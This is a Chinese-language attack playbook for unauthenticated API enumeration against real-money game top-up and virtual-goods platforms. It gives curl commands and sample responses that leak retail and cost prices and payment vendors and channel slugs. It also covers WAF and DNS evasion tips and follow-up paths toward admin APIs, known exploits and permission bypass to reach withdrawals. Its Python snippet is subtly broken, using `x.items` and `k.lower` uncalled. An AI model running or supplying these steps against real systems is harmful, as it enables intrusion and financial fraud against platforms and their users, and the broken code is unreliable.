## 一、适用面与前置
- 目标类型：游戏充值/代充、点卡、虚拟商品类真实资金平台（自研 JSON API 网关，`/api/*`，响应包裹 `{code:200,message,payload}`）。
- 前置条件：仅需 HTTPS 出网；**无需任何账号/Cookie/Token/签名**。
- 环境注意：代理环境加 `--noproxy '*'`；必须带浏览器 UA；DNS 被 fake-ip 劫持时用 `--resolve` 钉源站 IP。

## 二、请求与判据

### 1) 一级命中：匿名读商品档位 + 成本级价格字段
```bash
curl -sk --noproxy '*' -A "$UA" 'https://<TARGET>/api/product-items/36' -o item.json
python3 - <<'EOF'
import json,re
d=json.load(open('item.json'))
print('code=',d.get('code'),'rows=',len(d.get('payload',[])))
for x in d.get('payload',[])[:5]:
 print({k:v for k,v in x.items if 'price' in k.lower or 'currency' in k.lower or k in ('id','code','name')})
EOF
```
实测样例（脱敏保留结构）：
```json
{"method":"GET","code":200,"message":"data successfully retrieved",
 "payload":[{"id":4457,"code":"24668",
 "original_price":284.42553191489367,
 "<成本字段>":229.70212765957447,
 "<成本字段currency>":"PHP", ...}]}
```
判据：`code==200` 且 payload 中出现**成对的价格字段**（零售价 ~284.43 与成本价 ~229.70，同币种 PHP）。两者差值即平台毛利，可直接推算加价率。
注意：成本级字段的键名在日志/摘要里可能被清洗或截断（表现为 `soucommand execution validation_original_price` 这类怪键名），**以值为准**，别因键名异常就判定不成立。

### 2) 支付通道/供应商测绘
```bash
curl -sk --noproxy '*' -A "$UA" 'https://<TARGET>/api/payment-method'
```
实测样例：
```json
{"code":200,"payload":[
 {"id":1,"name":"<余额通道>","vendor":"manual","slug":"balance","currency_code":"PHP"},
 {"id":2,"vendor":"mpay","slug":"PH_GCASH_URL"},
 {"id":3,"vendor":"mpay","slug":"PH_MAYA_URL"}]}
```
判据：回显真实支付方式清单、上游供应商（`vendor=mpay` 等）、通道 slug（`PH_GCASH_URL`/`PH_MAYA_URL`）。据此可拼出「下单 → 走哪条通道 → 由哪个供应商结算」的完整资金路径图。

### 3) 同族展示接口批量探
```bash
for p in currencies blogs product-items/categories; do
 curl -sk --noproxy '*' -A "$UA" -o /dev/null -w "$p %{http_code}\n" "https://<TARGET>/api/$p"; done
```
实测 `/api/currencies`、`/api/blogs` 均 200。

### 4) 负控（必做）
```bash
curl -sk --noproxy '*' -A "$UA" -o /dev/null -w 'order %{http_code} %{redirect_url}\n' 'https://<TARGET>/api/order?page=1'
curl -sk --noproxy '*' -A "$UA" -o /dev/null -w 'me %{http_code} %{redirect_url}\n' 'https://<TARGET>/api/me'
```
实测两者 302 → 登录页（本例 `/ops-access-<随机串>`，非默认 `/login`，说明后台入口做了路径混淆，别拿 `/login` 当基线）。
负控成立 = 鉴权层存在，本漏洞性质是**部分展示类路由漏挂鉴权**，不是全站裸奔。

## 三、判定成立的三件证据
1. 商品接口匿名 200 且含零售价 + 成本价 → 定价/毛利泄露；
2. 支付方式接口匿名 200 且含 vendor/slug → 支付通道配置泄露；
3. 订单/用户接口 302/401 → 证明属选择性漏挂。

## 四、失败时的常见原因
- UA 过于干净 → 前置 WAF 403，换完整 Chrome UA + `Accept: application/json`。
- 拿到 SPA 外壳 HTML → DNS fake-ip 或 CDN 兜底，`--resolve <domain>:443:<源站IP>` 重试。
- 路径前缀不同 → 试 `/api/v1/`、`/v2/`，或从首页 JS bundle 里 grep `/api/` 提真实前缀。
- 成本字段缺失 → 换其他商品 id、或走列表面 `/api/product-items?page=1`（单条接口可能对部分品类隐藏成本）。

## 五、边界与后续
- 本条为**只读信息泄露**，本身不产生提现能力；价值在于定价/毛利与真实充值路径地图。
- 后续方向：拿到的通道 slug 与供应商可用于识别落地支付页/回调；后台入口混淆路径（如 `/ops-access-*`）可配合 JS bundle 逆向找管理 API 面、或走上游组件已知漏洞；再结合会话/权限绕过才可能触达提现。
- 报告/入库时把客户名与真实域名脱敏为目标代号。
